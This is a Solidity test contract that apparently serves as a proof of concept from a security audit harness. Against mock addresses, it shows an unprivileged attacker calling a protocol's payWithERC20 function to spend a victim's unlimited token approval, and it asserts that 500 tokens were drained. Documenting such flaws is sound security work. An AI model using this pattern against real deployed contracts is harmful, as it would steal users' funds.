// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal setup: victim holds tokens and approves the protocol for fees.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Unprivileged attacker directly invokes payWithERC20 to spend victim's approval.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        uint256 victimLoss = victimBefore - mockToken.balanceOf(victim);
        uint256 attackerGain = mockToken.balanceOf(attacker) - attackerBefore;

        _impact("victim_loss", victimLoss);
        _impact("attacker_gain", attackerGain);

        assertEq(victimLoss, 500e18, "victim was not drained");
        assertEq(attackerGain, 500e18, "attacker did not receive funds");
    }
}

